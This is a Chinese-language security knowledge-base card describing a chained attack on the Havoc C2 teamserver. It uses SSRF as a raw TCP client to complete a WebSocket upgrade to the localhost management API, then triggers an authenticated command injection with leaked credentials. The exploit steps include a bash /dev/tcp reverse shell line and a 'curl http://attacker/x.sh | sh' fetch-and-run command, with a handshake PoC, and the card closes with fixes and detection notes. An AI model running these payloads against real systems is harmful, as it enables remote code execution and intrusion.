---
id: web-generic-ssrf-c2-teamserver-websocket-upgrade-auth-rce
title: SSRF 原始 TCP 通道完成 WebSocket 升级：打 C2 teamserver 本机管理接口触发授权 RCE 的组合链
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-raw-tcp-websocket-upgrade-local-api-rce
tags:
- havoc
- c2
- ssrf
- websocket
- protocol-upgrade
- rce
- chained-exploit
- localhost
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1091
  verified_at: '2026-12-12T22:04:14+08:00'
  notes: 已对照原文与33张图核对：SSRF net.Dial原始TCP写WebSocket握手升级、RFC6455掩码帧、40056本机管理端口、凭据来自目录列举暴露的havoc.yaotl、升级后job队列收不到WS回显故用反弹shell，均与图23-33一致；wss需TLS层故明文SSRF不可达、非通杀边界与原文一致，confidence保持medium。已修正配置文件名havoc.yaotl。未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-c2-teamserver-websocket-upgrade-auth-rce/
draft: false
kb_aliases:
- SSRF 与授权 RCE 组合链
- SSRF 协议升级 WebSocket
- 打本机管理端口 SSRF
- ws 升级打 teamserver
- C2 管理接口 SSRF RCE
---

## 一句话结论

当 C2 teamserver 的授权 RCE 入口（payload 构建命令注入）只开在本机回环的 WebSocket 管理端口上，而未授权 SSRF 又能让 teamserver 自己发起任意 TCP 连接并写入数据时，可以把 SSRF 当“原始 TCP 客户端”用：先 `net.Dial` 到 `127.0.0.1:管理端口`，发送带 `Upgrade: websocket` 的 HTTP 请求完成协议升级，再按 RFC6455 构造带掩码的客户端帧，用泄露的账号密码登录管理 API 并调用 payload 生成接口，把 SSRF 升级为 teamserver 上的命令执行。

## 原理

- **两个原语各补一半**：SSRF 提供了“teamserver→任意地址的 TCP 连接+任意字节写入+（部分）读回”；授权 RCE 提供了“经管理 API 触发的命令注入”，但它只监听 `127.0.0.1`，外部不可直接访问。用 SSRF 访问回环端口即可把两者接起来。
- **协议错配与升级**：SSRF 走的是明文 TCP，管理端口是 WebSocket 服务。WebSocket 握手是普通 HTTP 请求带 `Upgrade: websocket`、`Connection: Upgrade`、`Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`，服务端回 `101 Switching Protocols` 后双方改用帧协议。只要目标 API 工作在 `ws://`（明文），SSRF 发出的明文 HTTP 请求就能完成升级。
- **为什么 wss 不行**：`https→wss` 的升级包与 `http→ws` 相同，区别在于需要先建立 TLS 层；SSRF 的 `net.Dial("tcp", ...)` 只给出明文 TCP，无法自行完成 TLS 握手，因此默认使用 wss 的 teamserver 无法用这条链打通（本链成立依赖目标关闭/降级了 TLS）。
- **帧协议**：升级后客户端帧必须带掩码——首字节 `0x81`（FIN+text），第二字节高位置 1 并写长度（≤125 直接写；126/127 后跟 2/8 字节长度），随后 4 字节随机 masking key，载荷按 `payload[i] ^ key[i%4]` 掩码。登录、payload 构建等 JSON 消息按帧发送即可。
- **凭据来源**：管理端 web 服务配置不当时（如目录列举/备份暴露），可在服务器上拿到含 teamserver 账号的配置文件（原文图33目录列举暴露的 `havoc.yaotl`）；拿到账号密码后才能“认证成功”并调用操作员接口。
- **盲执行**：协议升级后，WS 服务端的应答不会进入 SSRF 侧可通过 `COMMAND_GET_JOB` 取回的 job 队列（原文实测升级后收不到回显），因此命令注入的结果不可直接读回；需用反向 shell、出网 HTTP/DNS 请求等带外方式确认执行。
- **边界**：这条链不是通杀——要求管理端口绑定在本机、API 为 ws 而非 wss、且已获得有效账号；若端口对外暴露则不需要 SSRF，单独用授权 RCE 即可；若默认 wss 未降级，明文 SSRF 无法升级，链条断裂。

## 触发条件

- 未授权 SSRF 可用（如伪造 C2 agent + socket 转发指令），能对任意地址发起 TCP 连接、写入与有限读回。
- teamserver 管理 API（默认 40056 端口）只监听 `127.0.0.1`/内网，外部不可直接访问。
- 该 API 使用明文 `ws://`（TLS 被关闭/降级），而非默认 `wss://`。
- 已获得有效 teamserver 账号密码（配置泄露、弱口令等）。
- 注入的命令可通过反向连接或出网请求回连攻击者。

## 利用步骤

1. 先从管理 web 服务的错误暴露面（目录列举、备份文件、配置泄露）取得 teamserver 账号密码；确认管理端口只在本机开放。
2. 用 SSRF 的 socket open 指令登记 `127.0.0.1:管理端口`，再用 socket write 发送 WebSocket 握手：
   `GET /havoc/ HTTP/1.1` + `Host` + `Upgrade: websocket` + `Connection: Upgrade` + `Sec-WebSocket-Key: <16B base64>` + `Sec-WebSocket-Version: 13`。
3. 通过 SSRF 的读回通道确认响应出现 `101 Switching Protocols`（或观察连接状态），说明协议已升级。
4. 构造带掩码的客户端帧，发送登录认证 JSON；成功后发送 payload 构建请求，把注入串放进 `Service Name` 等进入编译命令的配置项，触发命令注入。
5. 由于无回显，注入命令使用反弹 shell（如 `bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'`）或向攻击者 HTTP 服务拉取脚本执行（如 `curl http://attacker/x.sh | sh`），在监听端确认命令以 teamserver 进程权限执行。

## PoC

```text
# 经 SSRF socket 写入的 WS 握手
GET /havoc/ HTTP/1.1
Host: 127.0.0.1:<管理端口>
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: 5NUvQyzkv9bpu376gKd2Lg==
Sec-WebSocket-Version: 13

# 客户端帧（掩码）骨架
[0x81][0x80|len][len 扩展字节][4B mask_key][masked_json_payload]
```

## 变体与关联

- 变体：任何“SSRF 能发原始 TCP + 本机存在 ws 管理接口 + 凭据可得”的组合都可套用——如将本链的两端换成其它 C2/管理面板的明文 WS API。
- 关联：本链由同产品的未授权 SSRF 卡（伪造 agent + COMMAND_SOCKET 端口转发）与授权 RCE 卡（payload 编译 Service Name 命令注入）组合而成；两卡分别记录了半条链的细节。
- 关联：`[[web-generic-http-smuggling-websocket-upgrade-proxy-mismatch]]` 讲的是代理层对 Upgrade 处理不当导致的走私，与本卡的“用 SSRF 充当 WS 客户端”不同。
- 边界：默认 wss + 管理端口对外 = 链不成立；原文也明确该组合依赖环境特殊设置，非通用方案。

## 检测与防御

- 修复：管理 API 强制 wss 并校验证书；payload 构建参数白名单化、禁止 `sh -c` 拼接（消除授权 RCE 本身）。
- 加固：teamserver 管理端口与业务网隔离、仅跳板可达；配置文件权限收紧并禁止 web 目录列举；agent 监听器对注册请求做强校验（消除 SSRF 本身）。
- 检测：teamserver 进程向本机管理端口发起 TCP 连接且伴随 `Upgrade: websocket` 流量；异常 AgentID 注册后紧跟 socket 转发；管理 API 出现非常规来源（127.0.0.1 但由 teamserver 自身进程发起）的登录与 payload 构建；构建期间子进程派生 curl/bash。
